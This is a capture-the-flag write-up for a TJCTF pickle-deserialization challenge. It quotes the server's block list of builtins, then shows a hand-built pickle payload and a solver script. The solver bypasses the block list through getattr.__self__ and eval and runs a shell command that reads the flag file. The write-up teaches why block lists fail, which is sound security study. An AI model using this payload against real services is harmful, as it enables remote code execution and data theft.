# TJCTF 2026 — misc/mind-blowers

**Category:** misc (pickle deserialization)
**Description:** "Rick has open sourced his mind blowers program! Now you can upload your own mind blowers and view them!"
**Service:** `nc tjc.tf 31422`
**Flag:** `tjctf{bl0ckl1st5_4r3_n0t_s4f3_3v3n_f0r_r1ck}`

## The server (`server.py`)

```python
BLOCKED_NAMES = {"eval", "exec", "compile", "__import__", "open",
                 "breakpoint", "input", "exit", "quit"}

class RestrictedUnpickler(pickle.Unpickler):
    def find_class(self, module, name):
        if module != "builtins":
            raise pickle.UnpicklingError("banned")
        if name in BLOCKED_NAMES:
            raise pickle.UnpicklingError("blocked")
        return super().find_class(module, name)
```

Accepts base64 pickle, unpickles via `RestrictedUnpickler`, prints `result`.

## The bypass

`getattr` is allowed in `builtins` and is a *bound method* of the builtins
module — so `getattr.__self__` returns the `builtins` module itself.
Once you have the module object, `getattr(builtins, 'eval')` returns `eval`
**without** going through `find_class` again. Game over.

## Payload (raw pickle opcodes, protocol 4)

```
c builtins\ngetattr\n   # outer getattr
c builtins\ngetattr\n   # second getattr (for eval lookup)
c builtins\ngetattr\n   # third getattr (object arg for inner call)
\x8c\x08__self__         # SHORT_BINUNICODE '__self__'
\x86                     # TUPLE2 -> (getattr, '__self__')
R                        # REDUCE -> builtins module
\x8c\x04eval            # SHORT_BINUNICODE 'eval'
\x86                     # TUPLE2 -> (builtins, 'eval')
R                        # REDUCE -> eval function
\x8c\xNN<payload>        # SHORT_BINUNICODE payload
\x85                     # TUPLE1 -> (payload,)
R                        # REDUCE -> eval(payload)
.                        # STOP
```

`pickle.dumps(obj)` won't construct this directly (it rejects "non-callable
first item"), so the payload is written byte-by-byte.

## Solver

```python
import pickle, base64

def encode_str(s):
    b = s.encode()
    return b'\x8c' + bytes([len(b)]) + b

def encode_global(mod, name):
    return b'c' + mod.encode() + b'\n' + name.encode() + b'\n'

PAYLOAD = '__import__("os").popen("cat /flag.txt").read()'

raw = b''.join([
    encode_global('builtins', 'getattr'),
    encode_global('builtins', 'getattr'),
    encode_global('builtins', 'getattr'),
    encode_str('__self__'), b'\x86', b'R',     # builtins
    encode_str('eval'),     b'\x86', b'R',     # eval
    encode_str(PAYLOAD),    b'\x85', b'R',     # eval(payload)
    b'.',
])
print(base64.b64encode(raw).decode())
```

```
$ python3 solve.py | nc tjc.tf 31422
=== Rick's Mind Blower Server v3 ===
Only safe memories allowed now!!!!
Upload a memory (base64 encoded) > Here is your memory: tjctf{bl0ckl1st5_4r3_n0t_s4f3_3v3n_f0r_r1ck}
```

## Why the blocklist fails

Once `getattr` is on the unpickler's stack, every subsequent attribute lookup
is just a Python call — `find_class` is **not** consulted. The blocklist only
filters the `GLOBAL` opcode. Allowing *any* generic introspection primitive
(`getattr`, `vars`, `__import__` look-alikes, `object.__subclasses__`, etc.)
trivially defeats it.
